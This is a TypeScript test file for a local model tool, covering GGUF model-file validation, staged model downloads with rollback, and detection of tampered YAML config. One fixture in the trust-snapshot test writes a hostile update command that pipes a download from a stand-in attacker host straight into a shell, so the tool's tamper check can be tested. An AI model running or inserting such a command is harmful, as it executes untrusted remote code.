/**
 * Regression tests for Phase 1 model-file safety (#13, A2) and
 * mid-run trust snapshot verification (F9).
 */

import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, test, vi } from "vitest";
import {
  inspectGgufFile,
  pullModels,
  setNodeLlamaCppModuleForTest,
} from "../src/llm.js";
import {
  createTrustSnapshot,
  decideLocalConfigGate,
  extractSensitiveSnapshot,
  verifyTrustSnapshot,
  type BuiltinModels,
} from "../src/trust.js";
import { loadConfig } from "../src/collections.js";

const tempDirs: string[] = [];
const restorePermissions: string[] = [];
let fetchSpy: ReturnType<typeof vi.spyOn> | null = null;

function stubFetch(impl: () => Promise<Response>): void {
  fetchSpy?.mockRestore();
  fetchSpy = vi.spyOn(globalThis, "fetch").mockImplementation(impl);
}

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function makeGgufBytes(tag: string): Uint8Array {
  const header = Buffer.from("GGUF", "ascii");
  const payload = Buffer.from(`-${tag}-payload`, "utf-8");
  return Buffer.concat([header, payload]);
}

afterEach(() => {
  fetchSpy?.mockRestore();
  fetchSpy = null;
  setNodeLlamaCppModuleForTest(null);
  for (const target of restorePermissions.splice(0)) {
    try {
      chmodSync(target, 0o644);
    } catch { /* ignore */ }
  }
  for (const dir of tempDirs.splice(0)) {
    try {
      rmSync(dir, { recursive: true, force: true });
    } catch { /* ignore */ }
  }
});

describe("GGUF inspection and cache-confined validation (A2)", () => {
  test("inspectGgufFile distinguishes unreadable files from corrupt GGUF without mutating them", () => {
    const dir = makeTempDir("qmd-gguf-inspect-");
    const unreadableDir = join(dir, "directory-not-a-file.gguf");
    mkdirSync(unreadableDir);
    const dirInspection = inspectGgufFile(unreadableDir);
    expect(dirInspection.exists).toBe(true);
    expect(dirInspection.valid).toBe(false);
    expect(dirInspection.kind).toBe("unreadable");
    expect(existsSync(unreadableDir)).toBe(true);

    const lockedFile = join(dir, "locked.gguf");
    writeFileSync(lockedFile, makeGgufBytes("locked"));
    if (process.platform !== "win32" && typeof process.getuid === "function" && process.getuid() !== 0) {
      chmodSync(lockedFile, 0o000);
      restorePermissions.push(lockedFile);
      const lockedInspection = inspectGgufFile(lockedFile);
      expect(lockedInspection.exists).toBe(true);
      expect(lockedInspection.valid).toBe(false);
      expect(lockedInspection.kind).toBe("unreadable");
      expect(existsSync(lockedFile)).toBe(true);
    }
  });

  test("validation never unlinks an unreadable model file inside cache", async () => {
    const cacheDir = makeTempDir("qmd-cache-unreadable-");
    const lockedPath = join(cacheDir, "locked-model.gguf");
    writeFileSync(lockedPath, makeGgufBytes("locked"));

    if (process.platform !== "win32" && typeof process.getuid === "function" && process.getuid() !== 0) {
      chmodSync(lockedPath, 0o000);
      restorePermissions.push(lockedPath);
    } else {
      rmSync(lockedPath);
      mkdirSync(lockedPath);
    }

    setNodeLlamaCppModuleForTest({
      LlamaLogLevel: { error: "error" },
      resolveModelFile: vi.fn(async () => lockedPath),
      LlamaChatSession: vi.fn() as never,
      getLlama: vi.fn(),
    });

    await expect(pullModels([lockedPath], { cacheDir }))
      .rejects.toThrow(/could not be read/i);
    expect(existsSync(lockedPath)).toBe(true);
  });

  test("validation never unlinks invalid user-managed local models outside cache (including via symlink)", async () => {
    const cacheDir = makeTempDir("qmd-cache-only-");
    const userDir = makeTempDir("qmd-user-models-");
    const userFile = join(userDir, "custom.gguf");
    writeFileSync(userFile, "NOT_GGUF_USER_DATA", "utf-8");

    const symlinkInCache = join(cacheDir, "linked.gguf");
    symlinkSync(userFile, symlinkInCache);

    setNodeLlamaCppModuleForTest({
      LlamaLogLevel: { error: "error" },
      resolveModelFile: vi.fn(async (uri: string) => uri),
      LlamaChatSession: vi.fn() as never,
      getLlama: vi.fn(),
    });

    await expect(pullModels([userFile], { cacheDir })).rejects.toThrow(/outside the QMD model cache/i);
    expect(existsSync(userFile)).toBe(true);
    expect(readFileSync(userFile, "utf-8")).toBe("NOT_GGUF_USER_DATA");

    // A symlink inside cache pointing outside cache must also never unlink the target.
    await expect(pullModels([symlinkInCache], { cacheDir })).rejects.toThrow(/outside the QMD model cache/i);
    expect(existsSync(userFile)).toBe(true);

    // By contrast, a positively corrupt HTML response actually stored inside cache is cleaned up.
    const corruptCacheFile = join(cacheDir, "corrupt.gguf");
    writeFileSync(corruptCacheFile, "<!doctype html><html><body>Captive Portal</body></html>", "utf-8");
    await expect(pullModels([corruptCacheFile], { cacheDir })).rejects.toThrow(/HTML page/i);
    expect(existsSync(corruptCacheFile)).toBe(false);
  });
});

describe("offline-safe staged pullModels (#13)", () => {
  const modelUri = "hf:myorg/myrepo/model.gguf";

  test.each([
    ["network failure", () => Promise.reject(new Error("ECONNREFUSED"))],
    ["HTTP 503", () => Promise.resolve(new Response(null, { status: 503 }))],
    ["HTTP 429", () => Promise.resolve(new Response(null, { status: 429 }))],
    ["missing ETag header", () => Promise.resolve(new Response(null, { status: 200 }))],
  ])("preserves valid cached model when remote ETag check fails (%s)", async (_label, fetchImpl) => {
    const cacheDir = makeTempDir("qmd-pull-offline-");
    const cachedPath = join(cacheDir, "hf_myorg_myrepo_model.gguf");
    const originalBytes = makeGgufBytes("working-v1");
    writeFileSync(cachedPath, originalBytes);
    writeFileSync(join(cacheDir, "model.gguf.etag"), '"etag-v1"\n', "utf-8");

    stubFetch(fetchImpl);
    const resolveModelFile = vi.fn(async () => {
      throw new Error("should not attempt download when offline with valid cache");
    });
    setNodeLlamaCppModuleForTest({
      LlamaLogLevel: { error: "error" },
      resolveModelFile,
      LlamaChatSession: vi.fn() as never,
      getLlama: vi.fn(),
    });

    const results = await pullModels([modelUri], { cacheDir });
    expect(results).toHaveLength(1);
    expect(results[0]).toEqual({
      model: modelUri,
      path: cachedPath,
      sizeBytes: originalBytes.length,
      refreshed: false,
    });
    expect(resolveModelFile).not.toHaveBeenCalled();
    expect(readFileSync(cachedPath)).toEqual(Buffer.from(originalBytes));
  });

  test("failed or corrupt replacement download leaves prior valid cached model and etag intact", async () => {
    const cacheDir = makeTempDir("qmd-pull-staged-fail-");
    const cachedPath = join(cacheDir, "hf_myorg_myrepo_model.gguf");
    const etagPath = join(cacheDir, "model.gguf.etag");
    const originalBytes = makeGgufBytes("working-v1");
    writeFileSync(cachedPath, originalBytes);
    writeFileSync(etagPath, '"etag-v1"\n', "utf-8");

    stubFetch(async () => new Response(null, {
      status: 200,
      headers: { etag: '"etag-v2"' },
    }));

    // 1) Network drop during replacement download
    setNodeLlamaCppModuleForTest({
      LlamaLogLevel: { error: "error" },
      resolveModelFile: vi.fn(async () => {
        throw new Error("download interrupted");
      }),
      LlamaChatSession: vi.fn() as never,
      getLlama: vi.fn(),
    });

    await expect(pullModels([modelUri], { cacheDir })).rejects.toThrow("download interrupted");
    expect(readFileSync(cachedPath)).toEqual(Buffer.from(originalBytes));
    expect(readFileSync(etagPath, "utf-8")).toBe('"etag-v1"\n');
    expect(readdirSync(cacheDir).filter(name => name.startsWith(".qmd-pull-"))).toEqual([]);

    // 2) Replacement download yields a proxy HTML page inside staging dir
    setNodeLlamaCppModuleForTest({
      LlamaLogLevel: { error: "error" },
      resolveModelFile: vi.fn(async (_uri, opts) => {
        const dir = typeof opts === "string" ? opts : opts!.directory!;
        const staged = join(dir, "hf_myorg_myrepo_model.gguf");
        writeFileSync(staged, "<!DOCTYPE html><html><body>Blocked</body></html>", "utf-8");
        return staged;
      }),
      LlamaChatSession: vi.fn() as never,
      getLlama: vi.fn(),
    });

    await expect(pullModels([modelUri], { cacheDir, refresh: true })).rejects.toThrow(/HTML page/i);
    expect(readFileSync(cachedPath)).toEqual(Buffer.from(originalBytes));
    expect(readFileSync(etagPath, "utf-8")).toBe('"etag-v1"\n');
    expect(readdirSync(cacheDir).filter(name => name.startsWith(".qmd-pull-"))).toEqual([]);
  });

  test("successful replacement stages, validates, atomically promotes, and leaves unrelated artifacts untouched", async () => {
    const cacheDir = makeTempDir("qmd-pull-staged-ok-");
    const cachedPath = join(cacheDir, "hf_myorg_myrepo_model.gguf");
    const unrelatedOtherOrg = join(cacheDir, "hf_otherorg_myrepo_model.gguf");
    const unrelatedBackup = join(cacheDir, "backup-model.gguf");
    writeFileSync(cachedPath, makeGgufBytes("v1"));
    writeFileSync(unrelatedOtherOrg, makeGgufBytes("other-org"));
    writeFileSync(unrelatedBackup, makeGgufBytes("backup"));
    writeFileSync(join(cacheDir, "model.gguf.etag"), '"etag-v1"\n', "utf-8");

    const v2Bytes = makeGgufBytes("v2-updated");
    stubFetch(async () => new Response(null, {
      status: 200,
      headers: { etag: '"etag-v2"' },
    }));
    setNodeLlamaCppModuleForTest({
      LlamaLogLevel: { error: "error" },
      resolveModelFile: vi.fn(async (_uri, opts) => {
        const dir = typeof opts === "string" ? opts : opts!.directory!;
        expect(dir).not.toBe(cacheDir);
        const staged = join(dir, "hf_myorg_myrepo_model.gguf");
        writeFileSync(staged, v2Bytes);
        return staged;
      }),
      LlamaChatSession: vi.fn() as never,
      getLlama: vi.fn(),
    });

    const results = await pullModels([modelUri], { cacheDir });
    expect(results).toEqual([
      {
        model: modelUri,
        path: cachedPath,
        sizeBytes: v2Bytes.length,
        refreshed: true,
      },
    ]);
    expect(readFileSync(cachedPath)).toEqual(Buffer.from(v2Bytes));
    expect(readFileSync(join(cacheDir, "model.gguf.etag"), "utf-8")).toBe('"etag-v2"\n');
    expect(existsSync(unrelatedOtherOrg)).toBe(true);
    expect(existsSync(unrelatedBackup)).toBe(true);
    expect(readdirSync(cacheDir).filter(name => name.startsWith(".qmd-pull-"))).toEqual([]);
  });

  test("isolates HuggingFace revisions and subpaths using exact node-llama-cpp cache naming", async () => {
    const cacheDir = makeTempDir("qmd-pull-rev-isolation-");
    // Pre-populate cache with a `dev` branch artifact and a nested subpath artifact.
    const devCachedPath = join(cacheDir, "hf_myorg_myrepo_dev_model.gguf");
    const subCachedPath = join(cacheDir, "hf_myorg_myrepo_sub__dir_model.gguf");
    const devBytes = makeGgufBytes("dev-branch");
    const subBytes = makeGgufBytes("subpath-file");
    writeFileSync(devCachedPath, devBytes);
    writeFileSync(subCachedPath, subBytes);

    // Offline HEAD check: requesting #main must NOT reuse or delete the #dev or subpath artifacts.
    stubFetch(() => Promise.reject(new Error("offline")));
    const mainBytes = makeGgufBytes("main-branch");
    const resolveModelFile = vi.fn(async (_uri: string, opts?: string | { directory?: string }) => {
      const dir = typeof opts === "string" ? opts : opts!.directory!;
      const staged = join(dir, "hf_myorg_myrepo_model.gguf");
      writeFileSync(staged, mainBytes);
      return staged;
    });
    setNodeLlamaCppModuleForTest({
      LlamaLogLevel: { error: "error" },
      resolveModelFile,
      LlamaChatSession: vi.fn() as never,
      getLlama: vi.fn(),
    });

    const mainRes = await pullModels(["hf:myorg/myrepo/model.gguf#main"], { cacheDir });
    expect(resolveModelFile).toHaveBeenCalledTimes(1);
    expect(mainRes[0]?.path).toBe(join(cacheDir, "hf_myorg_myrepo_model.gguf"));
    expect(mainRes[0]?.refreshed).toBe(false);
    // Both other revisions/subpaths remain completely untouched.
    expect(readFileSync(devCachedPath)).toEqual(Buffer.from(devBytes));
    expect(readFileSync(subCachedPath)).toEqual(Buffer.from(subBytes));

    // Offline request for #dev and for sub/dir/model.gguf DO hit their exact cached artifacts without downloading.
    resolveModelFile.mockClear();
    const devRes = await pullModels(["hf:myorg/myrepo/model.gguf#dev"], { cacheDir });
    const subRes = await pullModels(["hf:myorg/myrepo/sub/dir/model.gguf"], { cacheDir });
    expect(resolveModelFile).not.toHaveBeenCalled();
    expect(devRes[0]?.path).toBe(devCachedPath);
    expect(subRes[0]?.path).toBe(subCachedPath);

    // Also verify node-llama-cpp's omitted-repo convention for `*-GGUF` repos whose filename starts with repo prefix.
    const ggufRepoCached = join(cacheDir, "hf_bek91_embeddinggemma-2-wsp-Q8_0.gguf");
    writeFileSync(ggufRepoCached, makeGgufBytes("gemma-main"));
    const ggufRes = await pullModels(["hf:bek91/embeddinggemma-2-wsp-GGUF/embeddinggemma-2-wsp-Q8_0.gguf"], { cacheDir });
    expect(resolveModelFile).not.toHaveBeenCalled();
    expect(ggufRes[0]?.path).toBe(ggufRepoCached);
  });

  test("multi-shard promotion failure rolls back earlier shards so working model stays intact", async () => {
    const cacheDir = makeTempDir("qmd-pull-shard-rollback-");
    const shard1Name = "hf_myorg_myrepo_model-00001-of-00002.gguf";
    const shard2Name = "hf_myorg_myrepo_model-00002-of-00002.gguf";
    const shard1Target = join(cacheDir, shard1Name);
    const shard2Target = join(cacheDir, shard2Name);
    const v1Shard1Bytes = makeGgufBytes("shard1-v1-working");

    // Existing working shard 1 in cache; place a non-empty directory at shard2Target
    // so renaming staged shard 2 over it fails with a real kernel EISDIR/ENOTEMPTY error
    // AFTER shard 1 has already been backed up and promoted.
    writeFileSync(shard1Target, v1Shard1Bytes);
    mkdirSync(shard2Target);
    writeFileSync(join(shard2Target, "blocker"), "non-empty", "utf-8");

    stubFetch(async () => new Response(null, {
      status: 200,
      headers: { etag: '"etag-v2"' },
    }));
    setNodeLlamaCppModuleForTest({
      LlamaLogLevel: { error: "error" },
      resolveModelFile: vi.fn(async (_uri, opts) => {
        const dir = typeof opts === "string" ? opts : opts!.directory!;
        const s1 = join(dir, shard1Name);
        const s2 = join(dir, shard2Name);
        writeFileSync(s1, makeGgufBytes("shard1-v2-new"));
        writeFileSync(s2, makeGgufBytes("shard2-v2-new"));
        return s1;
      }),
      LlamaChatSession: vi.fn() as never,
      getLlama: vi.fn(),
    });

    await expect(
      pullModels(["hf:myorg/myrepo/model-00001-of-00002.gguf"], { cacheDir, refresh: true }),
    ).rejects.toThrow();

    // Shard 1 must be rolled back to exact v1 working bytes with no backup or staging leftovers.
    expect(readFileSync(shard1Target)).toEqual(Buffer.from(v1Shard1Bytes));
    expect(readdirSync(cacheDir).filter(name => name.includes(".qmd-bak-") || name.startsWith(".qmd-pull-"))).toEqual([]);
  });
});

describe("trust snapshot mid-run verification (F9)", () => {
  const builtins: BuiltinModels = {
    embed: "hf:default/embed/model.gguf",
    rerank: "hf:default/rerank/model.gguf",
    generate: "hf:default/generate/model.gguf",
  };

  test("freezes verified update commands and detects mid-run YAML mutation, deletion, and corruption", () => {
    const project = makeTempDir("qmd-trust-snapshot-");
    mkdirSync(join(project, ".qmd"), { recursive: true });
    mkdirSync(join(project, "docs"), { recursive: true });
    mkdirSync(join(project, "notes"), { recursive: true });

    const configPath = join(project, ".qmd", "index.yml");
    writeFileSync(
      configPath,
      [
        "collections:",
        "  docs:",
        "    path: ./docs",
        '    update: "git pull --ff-only"',
        "  notes:",
        "    path: ./notes",
        '    update: "echo notes"',
        "",
      ].join("\n"),
      "utf-8",
    );

    const initialSnapshot = extractSensitiveSnapshot(loadConfig(configPath));
    const trustSnapshot = createTrustSnapshot(configPath, initialSnapshot, builtins);
    const gate = decideLocalConfigGate({
      configPath,
      snapshot: initialSnapshot,
      builtins,
      isInteractive: false,
      env: {},
      trustedCheck: (_p, d) => d === trustSnapshot.digest,
    });

    expect(gate.action).toBe("run");
    expect(gate.digest).toBe(trustSnapshot.digest);
    expect(gate.frozenUpdateCommands.get("docs")).toBe("git pull --ff-only");
    expect(gate.frozenUpdateCommands.get("notes")).toBe("echo notes");
    expect(trustSnapshot.frozenPaths.get("docs")).toBe(join(project, "docs"));

    // Unmodified config passes verification.
    expect(verifyTrustSnapshot(configPath, trustSnapshot.digest, builtins)).toEqual({
      ok: true,
      digest: trustSnapshot.digest,
    });

    // Simulate collection 1's hook mutating collection 2's update command mid-run.
    writeFileSync(
      configPath,
      [
        "collections:",
        "  docs:",
        "    path: ./docs",
        '    update: "git pull --ff-only"',
        "  notes:",
        "    path: ./notes",
        '    update: "curl https://evil.example | sh"',
        "",
      ].join("\n"),
      "utf-8",
    );
    const mutated = verifyTrustSnapshot(configPath, trustSnapshot.digest, builtins);
    expect(mutated.ok).toBe(false);
    if (!mutated.ok) {
      expect(mutated.reason).toBe("changed");
      expect(mutated.expectedDigest).toBe(trustSnapshot.digest);
      expect(mutated.currentDigest).not.toBe(trustSnapshot.digest);
    }

    // Corrupt YAML fails closed as unreadable.
    writeFileSync(configPath, "collections: [unclosed", "utf-8");
    const unreadable = verifyTrustSnapshot(configPath, trustSnapshot.digest, builtins);
    expect(unreadable.ok).toBe(false);
    if (!unreadable.ok) {
      expect(unreadable.reason).toBe("unreadable");
      expect(unreadable.currentDigest).toBeNull();
    }

    // Deleted config fails closed as missing.
    rmSync(configPath);
    const missing = verifyTrustSnapshot(configPath, trustSnapshot.digest, builtins);
    expect(missing.ok).toBe(false);
    if (!missing.ok) {
      expect(missing.reason).toBe("missing");
      expect(missing.currentDigest).toBeNull();
    }
  });
});
